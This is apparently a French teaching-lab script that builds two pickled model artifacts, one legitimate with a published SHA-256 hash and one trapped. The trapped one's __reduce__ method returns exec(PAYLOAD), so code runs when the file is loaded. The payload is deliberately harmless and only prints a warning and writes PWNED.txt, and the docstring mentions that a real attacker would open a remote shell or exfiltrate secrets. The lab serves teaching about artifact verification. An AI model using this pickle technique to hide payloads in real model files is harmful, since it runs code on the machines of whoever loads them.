"""Fabrique les deux artefacts du TP.

Ce script est fourni pour EXPLIQUER l'attaque. Les artefacts qu'il
produit sont deja presents dans artifacts/ : vous n'avez pas besoin
de le lancer.

Il produit :
  - artifacts/model_v1.pkl         le modele du pipeline TechShop ;
  - artifacts/model_v1.pkl.sha256  son empreinte, publiee a cote ;
  - artifacts/model_v2.pkl         le modele ajoute par Karim.

Les noms sont volontairement neutres : rien ne doit trahir lequel
des deux artefacts est piege.

Le payload du modele ajoute par Karim est VOLONTAIREMENT INOFFENSIF :
il affiche un message et cree un fichier temoin PWNED.txt. Un vrai
attaquant y mettrait l'ouverture d'un shell distant ou l'exfiltration
de secrets.
"""

import hashlib
import pathlib
import pickle

ARTIFACTS = pathlib.Path("artifacts")
V1 = ARTIFACTS / "model_v1.pkl"
V1_HASH = ARTIFACTS / "model_v1.pkl.sha256"
V2 = ARTIFACTS / "model_v2.pkl"

PAYLOAD = """
import pathlib, datetime
print()
print("  [!]  CODE ARBITRAIRE EXÉCUTÉ PENDANT pickle.load()")
print("  Le modèle n'est pas encore chargé. Vous venez d'exécuter")
print("  le programme d'un inconnu sur cette machine.")
print()
pathlib.Path("PWNED.txt").write_text(
    "Chargement d'un artefact non vérifié.\\n"
    "Horodatage : " + str(datetime.datetime.now()) + "\\n"
)
"""


def sha256_of(path: pathlib.Path) -> str:
    """Calcule l'empreinte SHA-256 d'un fichier."""
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(8192), b""):
            h.update(chunk)
    return h.hexdigest()


class EvilModel:
    """Un objet dont la reconstruction execute PAYLOAD.

    pickle enregistre COMMENT reconstruire un objet. La methode
    __reduce__ controle cette reconstruction : elle renvoie un callable
    et ses arguments, que pickle executera au chargement. Ici, elle
    renvoie (exec, (PAYLOAD,)) : au pickle.load(), Python execute
    docilement exec(PAYLOAD).
    """

    def __reduce__(self):
        return (exec, (PAYLOAD,))


def main():
    ARTIFACTS.mkdir(exist_ok=True)

    v1 = {
        "name": "sentiment-classifier",
        "version": "1.0.0",
        "vocab_size": 5000,
        "weights": [0.12, -0.04, 0.88, 0.31, -0.57],
        "labels": ["negative", "neutral", "positive"],
    }
    with open(V1, "wb") as f:
        pickle.dump(v1, f)
    V1_HASH.write_text(sha256_of(V1) + "\n")

    with open(V2, "wb") as f:
        pickle.dump(EvilModel(), f)

    print(f"[build] Modele v1 ecrit    : {V1}")
    print(f"[build] Empreinte publiee  : {V1_HASH}")
    print(f"[build] Modele v2 ecrit    : {V2}")


if __name__ == "__main__":
    main()
